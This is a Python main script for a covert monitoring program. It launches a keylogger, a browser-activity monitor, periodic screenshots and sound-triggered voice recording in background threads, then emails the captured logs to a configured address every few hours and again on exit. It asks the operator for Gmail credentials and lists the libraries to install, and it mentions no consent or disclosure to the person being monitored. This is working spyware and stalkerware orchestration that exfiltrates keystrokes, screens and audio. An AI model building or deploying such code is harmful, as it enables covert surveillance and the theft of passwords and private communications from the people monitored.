import threading
import time
import os
from screenshot_capture import take_screenshots
from input_monitor import ReliableKeyLogger, EnhancedBrowserMonitor, periodic_tasks
from voice_recorder import VoiceRecorder
from email_logger import EmailLogger
from config import EMAIL_CONFIG, AUDIO_CONFIG

if __name__ == "__main__":
    print("Starting monitoring system with email reporting...")
    print(f"Logs will be saved in: {os.path.abspath('logs')}")
    
    # Verify email configuration
    if (EMAIL_CONFIG['sender_email'] == '<youremail>@gmail.com' or 
        EMAIL_CONFIG['sender_password'] == 'AppPassword'):
        print("WARNING: Please update EMAIL_CONFIG with your actual email credentials!")
    
    try:
        # Initialize email logger
        email_logger = EmailLogger(EMAIL_CONFIG)
        
        # Initialize keylogger
        key_logger = ReliableKeyLogger(email_logger)
        if not key_logger.start():
            print("Warning: Keylogger might not capture all keys")
        
        # Initialize browser monitor
        browser_monitor = EnhancedBrowserMonitor(email_logger)
        
        # Initialize voice recorder
        voice_recorder = VoiceRecorder(AUDIO_CONFIG, email_logger)
        
        # Start all threads
        threads = [
            threading.Thread(target=browser_monitor.monitor_browser_activity, daemon=True),
            threading.Thread(target=take_screenshots, args=(email_logger,), daemon=True),
            threading.Thread(target=voice_recorder.start_recording, daemon=True),
            threading.Thread(target=periodic_tasks, args=(key_logger, email_logger), daemon=True)
        ]
        
        for thread in threads:
            thread.start()
        
        print("Monitoring started successfully!")
        print(f"Logs will be sent to {EMAIL_CONFIG['admin_email']} every {EMAIL_CONFIG['send_interval']//3600} hours")
        print("Voice recording activated - will record when sound is detected")
        print("Press Ctrl+C to stop monitoring")
        
        # Keep main thread alive
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\nShutting down monitoring...")
            key_logger.save_log()  # Final save
            # Send final logs before exit
            email_logger.send_email_with_logs()
            print("Clean shutdown completed")
            
    except Exception as e:
        print(f"Critical error starting monitoring: {e}")
        print("Please check dependencies: pip install pyautogui pynput psutil pywin32 pygetwindow pyaudio")